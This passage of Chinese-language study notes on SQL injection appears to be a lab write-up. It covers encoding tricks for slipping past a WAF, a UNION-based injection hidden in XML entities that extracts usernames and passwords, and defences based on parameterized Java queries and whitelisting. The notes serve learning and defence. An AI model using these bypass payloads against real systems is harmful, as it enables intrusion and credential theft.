| `Unicode 编码` | `\u0061\u0064\u006d\u0069\u006e` | `\u0070\u0061\u0073\u0073\u0077\u006f\u0072\u0064` |
| `HTML 实体编码` | `&#97;&#100;&#109;&#105;&#110;` | `&#112;&#97;&#115;&#115;&#119;&#111;&#114;&#100;` |
| `XML 实体编码` | `&#x61;&#x64;&#x6d;&#x69;&#x6e;` | `&#x70;&#x61;&#x73;&#x73;&#x77;&#x6f;&#x72;&#x64;` |
| `Base64 编码` | `YWRtaW4=` | `cGFzc3dvcmQ=` |
| `Hex (十六进制)` | `0x61646d696e` | `\x70\x61\x73\x73\x77\x6f\x72\x64` |
| `Octal (八进制)` | `\141\144\155\151\156` | `\160\141\163\163\167\157\162\144` |
| `CHAR() 函数` | `CHAR(97,100,109,105,110)` | `CHAR(112,97,115,115,119,111,114,100)` |
| `前导零` | `000admin` | `0000password` |

> 这里推荐使用 cyberchef 或者 burpsuite 的hackvector插件

以XML混淆作为例子

```sql
测试输入是否被评估
<storeId>1</storeId>   // 608 unit
<storeId>1+1</storeId> // 675 unit

查询返回列数
<storeId>1 UNION SELECT NULL</storeId>  //有waf 可以用hackvector来编码
<@dec_entities>1 UNION SELECT 'hsjcha'</@dec_entities> // 只能返回一行

查询账号密码
<@dec_entities>1 UNION SELECT username || '~' || password FROM users</@dec_entities>

返回：administrator~o3021lzh9tihabrhzoef
```

## 防止SQL注入

参数化查询：在一般的查询中是把用户的输入直接拼接到SQL语句中，而参数化查询就是先写好一个框架，再把用户的输入用占号符 ‘?’ 来代替。这样做的好处就是把执行指令和输入数据彻底分开。可以用于：WHERE, INSERT, UPDATE 等等

### 易受SQL注入

```java
String query = "SELECT * FROM products WHERE category = '"+ input + "'";
Statement statement = connection.createStatement();
ResultSet resultSet = statement.executeQuery(query);
```

### 参数化写法

```java
PreparedStatement statement = connection.prepareStatement("SELECT * FROM products WHERE category = ?");
statement.setString(1, input);
ResultSet resultSet = statement.executeQuery();
```

这里的SQL注入会被当成一个文本名来查询，而不是当成指令来执行。

这里为了保证参数化有效，绝对不能包含任何来源地变量数据

但是在ORDER BY, 表或列名 不能使用参数化，因为SQL必须先知道你要查哪个表，才能预编译。所以还要加入白名单来配合使用，但就就算是这样也没有绝对安全可言。
